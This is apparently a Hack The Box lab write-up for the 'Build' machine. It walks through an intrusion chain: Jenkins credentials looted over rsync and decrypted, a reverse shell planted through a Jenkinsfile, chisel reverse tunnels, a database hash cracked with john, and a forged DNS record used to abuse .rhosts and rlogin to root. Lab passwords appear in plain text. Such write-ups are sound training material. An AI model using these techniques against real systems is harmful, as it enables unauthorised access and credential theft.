---
{"dg-publish":true,"permalink":"/ct-fs/htb/build/","dgShowFileTree":true,"dg-note-properties":{}}
---

#linux #web #gitea #jenkins #rsuite #rsync #rlogin #leaked_creds #DNS #zone_records
 #docker #container_escape #john #password_cracking #groovy #reverse_shell #SOCKS #chisel #reverse_tunneling #mysql #rhosts #powerdnsadmin

## Recon
![Pasted image 20261210132935.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261210132935.png)

### Nmap:
```zsh
# Nmap 7.991 scan initiated Thu Dec 10 16:08:37 2026 as: /usr/lib/nmap/nmap --privileged -p- -Pn -sC -sV -oA ./nmap_full 10.129.234.169
Nmap scan report for 10.129.234.169
Host is up (0.087s latency).
Not shown: 65526 closed tcp ports (reset)
PORT     STATE    SERVICE         VERSION
22/tcp   open     ssh             OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 47:21:73:e2:6b:96:cd:f9:13:11:af:40:c8:4d:d6:7f (ECDSA)
|_  256 2b:5e:ba:f3:72:d3:b3:09:df:25:41:29:09:f4:7b:f5 (ED25519)
53/tcp   open     domain          PowerDNS
| dns-nsid: 
|   NSID: pdns (70646e73)
|_  id.server: pdns
512/tcp  open     exec            netkit-rsh rexecd
513/tcp  open     login?
514/tcp  open     shell           Netkit rshd
873/tcp  open     rsync           (protocol version 31)
3000/tcp open     http            Golang net/http server
|_http-title: Gitea: Git with a cup of tea
| fingerprint-strings: 
|   GenericLines, Help, RTSPRequest: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 200 OK
|     Cache-Control: max-age=0, private, must-revalidate, no-transform
|     Content-Type: text/html; charset=utf-8
|     Set-Cookie: i_like_gitea=eb8b8080062c2d2a; Path=/; HttpOnly; SameSite=Lax
|     Set-Cookie: _csrf=82uR6gei-lwuetLNTaWCYIm3zp06MTc5NjkzNzMyOTkyMDU0Mjg1NQ; Path=/; Max-Age=86400; HttpOnly; SameSite=Lax
|     X-Frame-Options: SAMEORIGIN
|     Date: Thu, 10 Dec 2026 21:15:29 GMT
|     <!DOCTYPE html>
|     <html lang="en-US" class="theme-auto">
|     <head>
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <title>Gitea: Git with a cup of tea</title>
|     <link rel="manifest" href="data:application/json;base64,eyJuYW1lIjoiR2l0ZWE6IEdpdCB3aXRoIGEgY3VwIG9mIHRlYSIsInNob3J0X25hbWUiOiJHaXRlYTogR2l0IHdpdGggYSBjdXAgb2YgdGVhIiwic3RhcnRfdXJsIjoiaHR0cDovL2J1aWxkLnZsOjMwMDAvIiwiaWNvbnMiOlt7InNyYyI6Imh0dHA6Ly9idWlsZC52bDozMDAwL2Fzc2V0cy9pbWcvbG9nby5wbmciLCJ0eXBlIjoiaW1hZ2UvcG5nIiwic2l6ZXMiOiI1MTJ
|   HTTPOptions: 
|     HTTP/1.0 405 Method Not Allowed
|     Allow: HEAD
|     Allow: HEAD
|     Allow: GET
|     Cache-Control: max-age=0, private, must-revalidate, no-transform
|     Set-Cookie: i_like_gitea=1d0d9d5b14c55135; Path=/; HttpOnly; SameSite=Lax
|     Set-Cookie: _csrf=np0Iqf-Ul1bYfGn3XW2DuhZomO06MTc5NjkzNzMzMDM3NDY2MDI4Mw; Path=/; Max-Age=86400; HttpOnly; SameSite=Lax
|     X-Frame-Options: SAMEORIGIN
|     Date: Thu, 10 Dec 2026 21:15:30 GMT
|_    Content-Length: 0
3306/tcp filtered mysql
8081/tcp filtered blackice-icecap
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3000-TCP:V=7.991%I=7%D=12/10%Time=6B1B166E%P=x86_64-pc-linux-gnu%r(
SF:GenericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x2
SF:0text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad
SF:\x20Request")%r(GetRequest,2A8C,"HTTP/1\.0\x20200\x20OK\r\nCache-Contro
SF:l:\x20max-age=0,\x20private,\x20must-revalidate,\x20no-transform\r\nCon
SF:tent-Type:\x20text/html;\x20charset=utf-8\r\nSet-Cookie:\x20i_like_gite
SF:a=eb8b8080062c2d2a;\x20Path=/;\x20HttpOnly;\x20SameSite=Lax\r\nSet-Cook
SF:ie:\x20_csrf=82uR6gei-lwuetLNTaWCYIm3zp06MTc5NjkzNzMyOTkyMDU0Mjg1NQ;\x2
SF:0Path=/;\x20Max-Age=86400;\x20HttpOnly;\x20SameSite=Lax\r\nX-Frame-Opti
SF:ons:\x20SAMEORIGIN\r\nDate:\x20Thu,\x2010\x20Dec\x202026\x2021:15:29\x2
SF:0GMT\r\n\r\n<!DOCTYPE\x20html>\n<html\x20lang=\"en-US\"\x20class=\"them
SF:e-auto\">\n<head>\n\t<meta\x20name=\"viewport\"\x20content=\"width=devi
SF:ce-width,\x20initial-scale=1\">\n\t<title>Gitea:\x20Git\x20with\x20a\x2
SF:0cup\x20of\x20tea</title>\n\t<link\x20rel=\"manifest\"\x20href=\"data:a
SF:pplication/json;base64,eyJuYW1lIjoiR2l0ZWE6IEdpdCB3aXRoIGEgY3VwIG9mIHRl
SF:YSIsInNob3J0X25hbWUiOiJHaXRlYTogR2l0IHdpdGggYSBjdXAgb2YgdGVhIiwic3RhcnR
SF:fdXJsIjoiaHR0cDovL2J1aWxkLnZsOjMwMDAvIiwiaWNvbnMiOlt7InNyYyI6Imh0dHA6Ly
SF:9idWlsZC52bDozMDAwL2Fzc2V0cy9pbWcvbG9nby5wbmciLCJ0eXBlIjoiaW1hZ2UvcG5nI
SF:iwic2l6ZXMiOiI1MTJ")%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nC
SF:ontent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\
SF:n\r\n400\x20Bad\x20Request")%r(HTTPOptions,1A4,"HTTP/1\.0\x20405\x20Met
SF:hod\x20Not\x20Allowed\r\nAllow:\x20HEAD\r\nAllow:\x20HEAD\r\nAllow:\x20
SF:GET\r\nCache-Control:\x20max-age=0,\x20private,\x20must-revalidate,\x20
SF:no-transform\r\nSet-Cookie:\x20i_like_gitea=1d0d9d5b14c55135;\x20Path=/
SF:;\x20HttpOnly;\x20SameSite=Lax\r\nSet-Cookie:\x20_csrf=np0Iqf-Ul1bYfGn3
SF:XW2DuhZomO06MTc5NjkzNzMzMDM3NDY2MDI4Mw;\x20Path=/;\x20Max-Age=86400;\x2
SF:0HttpOnly;\x20SameSite=Lax\r\nX-Frame-Options:\x20SAMEORIGIN\r\nDate:\x
SF:20Thu,\x2010\x20Dec\x202026\x2021:15:30\x20GMT\r\nContent-Length:\x200\
SF:r\n\r\n")%r(RTSPRequest,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nConte
SF:nt-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\
SF:n400\x20Bad\x20Request");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Thu Dec 10 16:15:57 2026 -- 1 IP address (1 host up) scanned in 440.28 seconds
```
Initial Portscanning shows open ports for various services including SSH, DNS, Gitea, Netkit, and filtered ports for mysql and blackice



### Port 3000 (Gitea)


#### CVE-2026-97208 

![Pasted image 20261214103847.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214103847.png)
```zsh
┌──(kali㉿kali)-[~/CTF/HTB/build]
└─$ curl -X POST "http://build.vl:3000/api/v1/repos/buildadm/dev/push_mirrors" \
  -H "Authorization: token 5f325af37c2116bcc246c39c51bc0b66519a5325" \
  -H "Content-Type: application/json" \
  -d '{
    "remote_address": "http://build.vl:3000/hacker/clone3000.git",
    "remote_username": "hackerman",
    "remote_password": "password",
    "interval": "8h",
    "sync_on_commit": true
  }'
{"message":"user should be an owner or a collaborator with admin write of a repository","url":"http://build.vl:3000/api/swagger"}
```
Scan results suggested the Gitea instance running on this server may be vulnerable to an authentication bypass vulnerability. However, we find that it is not.

## Initial Access
### Port 873 (rsync)
```zsh
rsync --list-only -h rsync://build.vl
backups        	backups
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/CTF/HTB/build/scanning]
└─$ rsync --list-only -h rsync://build.vl/backups
drwxr-xr-x          4.10K 2024/05/02 09:26:31 .
-rw-r--r--           376M 2024/05/02 09:26:19 jenkins.tar.gz

```
Poking around with rsync we see if there are any modules on the server that don't require auth. As a result we use `rsync` to connect and see a `backups` module with a jenkins backup archive inside. Let's pull it down to our attack machine.

```zsh
rsync -av rsync://build.vl/backups .
receiving incremental file list
./
jenkins.tar.gz
got file_sum
renaming .jenkins.tar.gz.tTUHTj to jenkins.tar.gz
touch_up_dirs: . (0)
recv_files phase=1
generate_files phase=2
recv_files phase=2
recv_files finished
generate_files phase=3
generate_files finished

sent 50 bytes  received 376,381,276 bytes  3,230,740.00 bytes/sec
total size is 376,289,280  speedup is 1.00

┌──(kali㉿kali)-[~/…/build/loot/rsync/jenkins]
└─$ ls
total 359M
4.0K drwxr-xr-x 2 kali kali 4.0K May  2  2024 .
4.0K drwxr-xr-x 3 kali kali 4.0K Dec 14 16:48 ..
359M -rw-r--r-- 1 kali kali 359M May  2  2024 jenkins.tar.gz


```
We successfully pull down the Jenkins archive to our machine.
#### Leaked Credentials
```zsh
──(kali㉿kali)-[~/…/jenkins/jenkins_configuration/jobs/build]
└─$ ls
total 28K
4.0K drwxr-xr-x 4 kali kali 4.0K May  2  2024 .
4.0K drwxr-xr-x 3 kali kali 4.0K May  2  2024 ..
4.0K drwxr-xr-x 2 kali kali 4.0K May  2  2024 computation
8.0K -rw-r--r-- 1 kali kali 4.9K May  2  2024 config.xml
4.0K drwxr-xr-x 3 kali kali 4.0K May  2  2024 jobs
4.0K -rw-r--r-- 1 kali kali  995 May  2  2024 state.xml
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/…/jenkins/jenkins_configuration/jobs/build]
└─$ cat config.xml                           
<?xml version='1.1' encoding='UTF-8'?>
<jenkins.branch.OrganizationFolder plugin="branch-api@2.1163.va_f1064e4a_a_f3">
  <actions/>
  <description>dev</description>
  <displayName>dev</displayName>
  <properties>
    <jenkins.branch.OrganizationChildHealthMetricsProperty>
      <templates>
        <com.cloudbees.hudson.plugins.folder.health.WorstChildHealthMetric plugin="cloudbees-folder@6.901.vb_4c7a_da_75da_3">
          <nonRecursive>false</nonRecursive>
        </com.cloudbees.hudson.plugins.folder.health.WorstChildHealthMetric>
      </templates>
    </jenkins.branch.OrganizationChildHealthMetricsProperty>
    <jenkins.branch.OrganizationChildOrphanedItemsProperty>
      <strategy class="jenkins.branch.OrganizationChildOrphanedItemsProperty$Inherit"/>
    </jenkins.branch.OrganizationChildOrphanedItemsProperty>
    <jenkins.branch.OrganizationChildTriggersProperty>
      <templates>
        <com.cloudbees.hudson.plugins.folder.computed.PeriodicFolderTrigger plugin="cloudbees-folder@6.901.vb_4c7a_da_75da_3">
          <spec>H H/4 * * *</spec>
          <interval>86400000</interval>
        </com.cloudbees.hudson.plugins.folder.computed.PeriodicFolderTrigger>
      </templates>
    </jenkins.branch.OrganizationChildTriggersProperty>
    <com.cloudbees.hudson.plugins.folder.properties.FolderCredentialsProvider_-FolderCredentialsProperty plugin="cloudbees-folder@6.901.vb_4c7a_da_75da_3">
      <domainCredentialsMap class="hudson.util.CopyOnWriteMap$Hash">
        <entry>
          <com.cloudbees.plugins.credentials.domains.Domain plugin="credentials@1337.v60b_d7b_c7b_c9f">
            <specifications/>
          </com.cloudbees.plugins.credentials.domains.Domain>
          <java.util.concurrent.CopyOnWriteArrayList>
            <com.cloudbees.plugins.credentials.impl.UsernamePasswordCredentialsImpl plugin="credentials@1337.v60b_d7b_c7b_c9f">
              <id>e4048737-7acd-46fd-86ef-a3db45683d4f</id>
              <description></description>
              <username>buildadm</username>
              <password>{AQAAABAAAAAQUNBJaKiUQNaRbPI0/VMwB1cmhU/EHt0chpFEMRLZ9v0=}</password>
              <usernameSecret>false</usernameSecret>
            </com.cloudbees.plugins.credentials.impl.UsernamePasswordCredentialsImpl>
          </java.util.concurrent.CopyOnWriteArrayList>
        </entry>
      </domainCredentialsMap>
    </com.cloudbees.hudson.plugins.folder.properties.FolderCredentialsProvider_-FolderCredentialsProperty>
    <jenkins.branch.NoTriggerOrganizationFolderProperty>
      <branches>.*</branches>
      <strategy>NONE</strategy>
    </jenkins.branch.NoTriggerOrganizationFolderProperty>
  </properties>
  <folderViews class="jenkins.branch.OrganizationFolderViewHolder">
    <owner reference="../.."/>
  </folderViews>
  <healthMetrics/>
  <icon class="jenkins.branch.MetadataActionFolderIcon">
    <owner class="jenkins.branch.OrganizationFolder" reference="../.."/>
  </icon>
  <orphanedItemStrategy class="com.cloudbees.hudson.plugins.folder.computed.DefaultOrphanedItemStrategy" plugin="cloudbees-folder@6.901.vb_4c7a_da_75da_3">
    <pruneDeadBranches>true</pruneDeadBranches>
    <daysToKeep>-1</daysToKeep>
    <numToKeep>-1</numToKeep>
    <abortBuilds>false</abortBuilds>
  </orphanedItemStrategy>
  <triggers>
    <com.cloudbees.hudson.plugins.folder.computed.PeriodicFolderTrigger plugin="cloudbees-folder@6.901.vb_4c7a_da_75da_3">
      <spec>* * * * *</spec>
      <interval>60000</interval>
    </com.cloudbees.hudson.plugins.folder.computed.PeriodicFolderTrigger>
  </triggers>
  <disabled>false</disabled>
  <navigators>
    <org.jenkinsci.plugin.gitea.GiteaSCMNavigator plugin="gitea@1.4.7">
      <serverUrl>http://172.18.0.2:3000</serverUrl>
      <repoOwner>buildadm</repoOwner>
      <credentialsId>e4048737-7acd-46fd-86ef-a3db45683d4f</credentialsId>
      <traits>
        <org.jenkinsci.plugin.gitea.BranchDiscoveryTrait>
          <strategyId>1</strategyId>
        </org.jenkinsci.plugin.gitea.BranchDiscoveryTrait>
        <org.jenkinsci.plugin.gitea.OriginPullRequestDiscoveryTrait>
          <strategyId>1</strategyId>
        </org.jenkinsci.plugin.gitea.OriginPullRequestDiscoveryTrait>
        <org.jenkinsci.plugin.gitea.ForkPullRequestDiscoveryTrait>
          <strategyId>1</strategyId>
          <trust class="org.jenkinsci.plugin.gitea.ForkPullRequestDiscoveryTrait$TrustContributors"/>
        </org.jenkinsci.plugin.gitea.ForkPullRequestDiscoveryTrait>
      </traits>
    </org.jenkinsci.plugin.gitea.GiteaSCMNavigator>
  </navigators>
  <projectFactories>
    <org.jenkinsci.plugins.workflow.multibranch.WorkflowMultiBranchProjectFactory plugin="workflow-multibranch@773.vc4fe1378f1d5">
      <scriptPath>Jenkinsfile</scriptPath>
    </org.jenkinsci.plugins.workflow.multibranch.WorkflowMultiBranchProjectFactory>
  </projectFactories>
  <buildStrategies/>
  <strategy class="jenkins.branch.DefaultBranchPropertyStrategy">
    <properties class="empty-list"/>
  </strategy>
</jenkins.branch.OrganizationFolder>
```
Inside the archive we find a config file at `jobs/build/config.xml` which seems to contain hardcoded creds for the `buildadm` user. 

```zsh
┌──(p3v)─(kali㉿kali)-[~/…/build/exploit/initial_access/jenkins-decrypt]
└─$ python3 decrypt.py master.key hudson.util.Secret config.xml
Git1234!

```
Using a jenkins-decryptor found online we are able to edit the script (updating the script to pycryptodome dependencies and changing the base64.decodestring and encodestring functions to their updated `base64.decode` and `base64.encode`). From there we run it feeding it the `master.key` and `hudson.util.Secret` files from inside `/secrets/` in the archive and successfully decode user `buildadm` on the gitea server.

#### Editing Gitea repo with reverse shell
![Pasted image 20261214144840.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214144840.png)
From there we authenticate back into Gitea as `buildadm` and have write privileges over the `Jenkinsfile` inside the `dev` repo. As you can see from the default it runs system commands. Let's see if we could edit it to run a reverse shell.

![Pasted image 20261214145216.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214145216.png)

```zsh
┌──(kali㉿kali)-[~/…/HTB/build/exploit/initial_access]
└─$ nc -lnvp 8888           
listening on [any] 8888 ...
connect to [10.10.14.109] from (UNKNOWN) [10.129.166.253] 46158
bash: cannot set terminal process group (7): Inappropriate ioctl for device
bash: no job control in this shell
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# 

```
We successfully edit the groovy script and get a call back to our netcat listener on our attack machine.

```zsh
ls -lash /
total 60K
4.0K drwxr-xr-x   1 root root 4.0K May  9  2024 .
4.0K drwxr-xr-x   1 root root 4.0K May  9  2024 ..
   0 -rwxr-xr-x   1 root root    0 May  9  2024 .dockerenv
   0 lrwxrwxrwx   1 root root    7 Jan 10  2024 bin -> usr/bin
4.0K drwxr-xr-x   2 root root 4.0K Dec  9  2023 boot
   0 drwxr-xr-x   5 root root  340 Dec 14 19:27 dev
4.0K drwxr-xr-x   1 root root 4.0K May  9  2024 etc
4.0K drwxr-xr-x   2 root root 4.0K Dec  9  2023 home
   0 lrwxrwxrwx   1 root root    7 Jan 10  2024 lib -> usr/lib
   0 lrwxrwxrwx   1 root root    9 Jan 10  2024 lib32 -> usr/lib32
   0 lrwxrwxrwx   1 root root    9 Jan 10  2024 lib64 -> usr/lib64
   0 lrwxrwxrwx   1 root root   10 Jan 10  2024 libx32 -> usr/libx32
4.0K drwxr-xr-x   2 root root 4.0K Jan 10  2024 media
4.0K drwxr-xr-x   2 root root 4.0K Jan 10  2024 mnt
4.0K drwxr-xr-x   1 root root 4.0K Jan 16  2024 opt
   0 dr-xr-xr-x 238 root root    0 Dec 14 19:27 proc
4.0K drwxr-xr-x   3 root root 4.0K May  2  2024 root
4.0K drwxr-xr-x   1 root root 4.0K Jan 16  2024 run
   0 lrwxrwxrwx   1 root root    8 Jan 10  2024 sbin -> usr/sbin
4.0K drwxr-xr-x   2 root root 4.0K Jan 10  2024 srv
   0 dr-xr-xr-x  13 root root    0 Dec 14 19:27 sys
4.0K drwxrwxrwt   1 root root 4.0K Dec 14 19:28 tmp
4.0K drwxr-xr-x   1 root root 4.0K Jan 10  2024 usr
8.0K drwxr-xr-x   1 root root 4.0K Jan 16  2024 var
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main#
```
Initial Enumeration shows that we are in a docker container. 

```zsh
root@5ac6c7d6fb8e:/var/jenkins_home/workspace/build_dev_main# id; uname -a
id; uname -a
uid=0(root) gid=0(root) groups=0(root)
Linux 5ac6c7d6fb8e 5.15.0-144-generic #157-Ubuntu SMP Mon Jun 16 07:33:10 UTC 2025 x86_64 GNU/Linux
```
Some self enumeration reveals we are the root user on this container. That should help us breakout that much easier...hopefully

```zsh
root@5ac6c7d6fb8e:/# cd
cd
root@5ac6c7d6fb8e:~# ls -lash
ls -lash
total 20K
4.0K drwxr-xr-x 3 root root 4.0K May  2  2024 .
4.0K drwxr-xr-x 1 root root 4.0K May  9  2024 ..
   0 lrwxrwxrwx 1 root root    9 May  1  2024 .bash_history -> /dev/null
4.0K -r-------- 1 root root   35 May  1  2024 .rhosts
4.0K drwxr-xr-x 2 root root 4.0K May  1  2024 .ssh
4.0K -rw------- 1 root root   33 Apr 15  2025 user.txt

```
enumerating our home directory inside the container we find `user.txt` and a `.ssh` folder.

## Privilege Escalation
### Enumerating MySQL
```zsh
┌──(kali㉿kali)-[~/…/HTB/build/exploit/initial_access]
└─$ chisel server --reverse --port 8001
2026/12/14 18:13:13 server: Reverse tunnelling enabled
2026/12/14 18:13:13 server: Fingerprint MfZ3+2wPRJQeGurK8l9meLhGYyGXilq2Ii+k9x8CNcs=
2026/12/14 18:13:13 server: Listening on http://0.0.0.0:8001
2026/12/14 18:17:15 server: session#1: Open (user=- addr=10.129.166.253:47712 remotes=R:0.0.0.0:8090:10.129.166.253:3306)
2026/12/14 18:17:15 server: session#1: tun: proxy#R:8090=>10.129.166.253:3306: Listening

root@5ac6c7d6fb8e:~# ./chisel client 10.10.14.109:8001 R:8090:10.129.166.253:3306
./chisel client 10.10.14.109:8001 R:8090:10.129.166.253:3306
2026/12/14 23:16:40 client: Connecting to ws://10.10.14.109:8001
2026/12/14 23:16:41 client: Connected (Latency 89.035622ms)

```
Now that we have a session we can then connect to the MySQL instance that got filtered in our original nmap scan. Using `chisel` we setup a reverse tunnel and connect the internal mysql database port (3306) to a local port (8090) on our attack machine.

```zsh
┌──(kali㉿kali)-[~/…/HTB/build/exploit/initial_access]
└─$ mysql -P 8090 -u root
WARNING: option --ssl-verify-server-cert is disabled, because of an insecure passwordless login.
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 68
Server version: 11.3.2-MariaDB-1:11.3.2+maria~ubu2204 mariadb.org binary distribution

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| powerdnsadmin      |
| sys                |
+--------------------+
5 rows in set (0.094 sec)

```
Since our user is `root` inside the container it uses that context to connect without authentication.

#### Leaked Credentials MySQL DB
```zsh
MariaDB [sys]> use powerdnsadmin;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed
MariaDB [powerdnsadmin]> show tables;
+-------------------------+
| Tables_in_powerdnsadmin |
+-------------------------+
| account                 |
| account_user            |
| alembic_version         |
| apikey                  |
| apikey_account          |
| comments                |
| cryptokeys              |
| domain                  |
| domain_apikey           |
| domain_setting          |
| domain_template         |
| domain_template_record  |
| domain_user             |
| domainmetadata          |
| domains                 |
| history                 |
| records                 |
| role                    |
| sessions                |
| setting                 |
| supermasters            |
| tsigkeys                |
| user                    |
+-------------------------+
23 rows in set (0.090 sec)

MariaDB [powerdnsadmin]> describe user;
+------------+--------------+------+-----+---------+----------------+
| Field      | Type         | Null | Key | Default | Extra          |
+------------+--------------+------+-----+---------+----------------+
| id         | int(11)      | NO   | PRI | NULL    | auto_increment |
| username   | varchar(64)  | YES  | UNI | NULL    |                |
| password   | varchar(64)  | YES  |     | NULL    |                |
| firstname  | varchar(64)  | YES  |     | NULL    |                |
| lastname   | varchar(64)  | YES  |     | NULL    |                |
| email      | varchar(128) | YES  |     | NULL    |                |
| otp_secret | varchar(16)  | YES  |     | NULL    |                |
| role_id    | int(11)      | YES  | MUL | NULL    |                |
| confirmed  | tinyint(1)   | NO   |     | NULL    |                |
+------------+--------------+------+-----+---------+----------------+
9 rows in set (0.087 sec)

MariaDB [powerdnsadmin]> select * from user;
+----+----------+--------------------------------------------------------------+-----------+----------+----------------+------------+---------+-----------+
| id | username | password                                                     | firstname | lastname | email          | otp_secret | role_id | confirmed |
+----+----------+--------------------------------------------------------------+-----------+----------+----------------+------------+---------+-----------+
|  1 | admin    | $2b$12$s1hK0o7YNkJGfu5poWx.0u1WLqKQIgJOXWjjXz7Ze3Uw5Sc2.hsEq | admin     | admin    | admin@build.vl | NULL       |       1 |         0 |
+----+----------+--------------------------------------------------------------+-----------+----------+----------------+------------+---------+-----------+
1 row in set (0.092 sec)

```
From there we successfully enumerate the `admin` user account and a password hash inside the `powerdnsadmin` table.
##### Cracking Admin's Hash
```zsh
┌──(kali㉿kali)-[~/…/HTB/build/loot/hashes]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt admin.hash
Using default input encoding: UTF-8
Loaded 1 password hash (bcrypt [Blowfish 32/64 X3])
Cost 1 (iteration count) is 4096 for all loaded hashes
Will run 4 OpenMP threads
Note: Passwords longer than 24 [worst case UTF-8] to 72 [ASCII] truncated (property of the hash)
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
winston          (?)     
1g 0:00:00:17 DONE (2026-12-14 18:25) 0.05571g/s 74.21p/s 74.21c/s 74.21C/s winston..incubus
Use the "--show" option to display all of the cracked passwords reliably
Session completed

```
We successfully crack the hash offline using `john` to reveal the `admin` user's password.
#### Enumerating powerdnsadmin zones
```zsh
Database changed
MariaDB [powerdnsadmin]> select * from records;
+----+-----------+----------------------+------+------------------------------------------------------------------------------------------+------+------+----------+-----------+------+
| id | domain_id | name                 | type | content                                                                                  | ttl  | prio | disabled | ordername | auth |
+----+-----------+----------------------+------+------------------------------------------------------------------------------------------+------+------+----------+-----------+------+
|  8 |         1 | db.build.vl          | A    | 172.18.0.4                                                                               |   60 |    0 |        0 | NULL      |    1 |
|  9 |         1 | gitea.build.vl       | A    | 172.18.0.2                                                                               |   60 |    0 |        0 | NULL      |    1 |
| 10 |         1 | intern.build.vl      | A    | 172.18.0.1                                                                               |   60 |    0 |        0 | NULL      |    1 |
| 11 |         1 | jenkins.build.vl     | A    | 172.18.0.3                                                                               |   60 |    0 |        0 | NULL      |    1 |
| 12 |         1 | pdns-worker.build.vl | A    | 172.18.0.5                                                                               |   60 |    0 |        0 | NULL      |    1 |
| 13 |         1 | pdns.build.vl        | A    | 172.18.0.6                                                                               |   60 |    0 |        0 | NULL      |    1 |
| 14 |         1 | build.vl             | SOA  | a.misconfigured.dns.server.invalid hostmaster.build.vl 2024050201 10800 3600 604800 3600 | 1500 |    0 |        0 | NULL      |    1 |
+----+-----------+----------------------+------+------------------------------------------------------------------------------------------+------+------+----------+-----------+------+
7 rows in set (0.088 sec)

```
Further in the db we also find a `records` table listing various DNS entries for webapps on the server with our powerdnsadmin server running on `172.18.0.6`. 

#### Accessing PowerDNSAdmin service locally
```zsh
┌──(kali㉿kali)-[~/…/HTB/build/exploit/initial_access]
└─$ chisel server --reverse --port 9050
2026/12/14 18:44:44 server: Reverse tunnelling enabled
2026/12/14 18:44:44 server: Fingerprint U/N0k0O0YSUIAqAhNrqb+ZJfxKIiJyLOjFHhhv5L13U=
2026/12/14 18:44:44 server: Listening on http://0.0.0.0:9050
2026/12/14 18:47:28 server: session#1: Open (user=- addr=10.129.166.253:58690 remotes=R:127.0.0.1:1080:socks)
2026/12/14 18:47:28 server: session#1: tun: proxy#R:127.0.0.1:1080=>socks: Listening

root@5ac6c7d6fb8e:~# ./chisel client 10.10.14.109:9050 R:socks
./chisel client 10.10.14.109:9050 R:socks
2026/12/14 23:46:53 client: Connecting to ws://10.10.14.109:9050
2026/12/14 23:46:54 client: Connected (Latency 83.396356ms)

```
Changing our tunnel to a dynamic reverse tunnel we can access the internal machine via `proxychains`. 
>[!note]
>Make sure you setup `/etc/proxychains4.conf` to use a socks5 proxy at port 1080 at the bottom of the config (if using default ports for your proxy).
>![Pasted image 20261214155554.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214155554.png)

##### Finding rhosts
```zsh
root@5ac6c7d6fb8e:~# cat .rhosts
cat .rhosts
admin.build.vl +
intern.build.vl +

```
From our home dir we also see that `.rhosts` exists which aligns with the `rlogin` service we found running externally. This suggests these two subdomains can login to the main server without credentials. But let's see if we can reach that server now that our proxy is active.

>[!Note]
>rhosts is essentially the sudoers file of rsuite. It tells the system which remote hosts can perform rsuite actions (i.e rlogin, rsh, rcp, etc.) without authentication


#### Compromising Zone Records
![Pasted image 20261214155826.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214155826.png)
Setting up our SOCKS proxy in the browser via `foxyproxy` we successfully load the PowerDNS-Admin page on our attack machine by visiting the IP address from the sql db table entry we found.

![Pasted image 20261214155938.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214155938.png)
We successfully login with `admin` and the password `winston` that we cracked from earlier.

![Pasted image 20261214160023.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214160023.png)
Looking into the zone records for the main domain we see our table from the db we enumerated earlier with the "intern" subdomain pointing to another 172 address but there is a distinct lack of the `admin` subdomain from the `.rhosts` file we plundered inside the container. Let's see if we can configure the record for admin and point it to our machine instead.

![Pasted image 20261214160356.png](/img/user/CTFs/HTB/Images/Build%20Images/Pasted%20image%2020261214160356.png)
We then click "Add Record", Fill in the data for the admin subdomain making sure to point it to our attack machine IP, and then click "Save Changes" and "Apply Changes" to make the record save to the zone list. I also edited the TTL of the record later to 1 minute instead of an hour as the default.

#### Abusing rhosts to escalate via rlogin

```zsh
┌──(kali㉿kali)-[~/…/HTB/build/exploit/initial_access]
└─$ sudo rlogin 10.129.166.253      
Welcome to Ubuntu 22.04.5 LTS (GNU/Linux 5.15.0-144-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

 System information as of Tue Dec 15 12:05:41 AM UTC 2026

  System load:  0.17              Processes:             184
  Usage of /:   65.3% of 9.75GB   Users logged in:       0
  Memory usage: 36%               IPv4 address for eth0: 10.129.166.253
  Swap usage:   0%


Expanded Security Maintenance for Applications is not enabled.

1 update can be applied immediately.
1 of these updates is a standard security update.
To see these additional updates run: apt list --upgradable

Enable ESM Apps to receive additional future security updates.
See https://ubuntu.com/esm or run: sudo pro status


The list of available updates is more than a week old.
To check for new updates run: sudo apt update

root@build:~# id
uid=0(root) gid=0(root) groups=0(root)
root@build:~# ls -lash /root
total 56K
4.0K drwx------  8 root root 4.0K Jul 24  2025 .
4.0K drwxr-xr-x 19 root root 4.0K Jul 24  2025 ..
   0 lrwxrwxrwx  1 root root    9 Jul 24  2025 .bash_history -> /dev/null
4.0K -rw-r--r--  1 root root 3.1K Oct 15  2021 .bashrc
4.0K drwx------  2 root root 4.0K Jul 22  2025 .cache
4.0K drwx------  4 root root 4.0K May  1  2024 .config
4.0K -rw-r--r--  1 root root 3.6K Jul 23  2025 int
4.0K -rw-------  1 root root   20 Jul 23  2025 .lesshst
4.0K drwxr-xr-x  3 root root 4.0K May  1  2024 .local
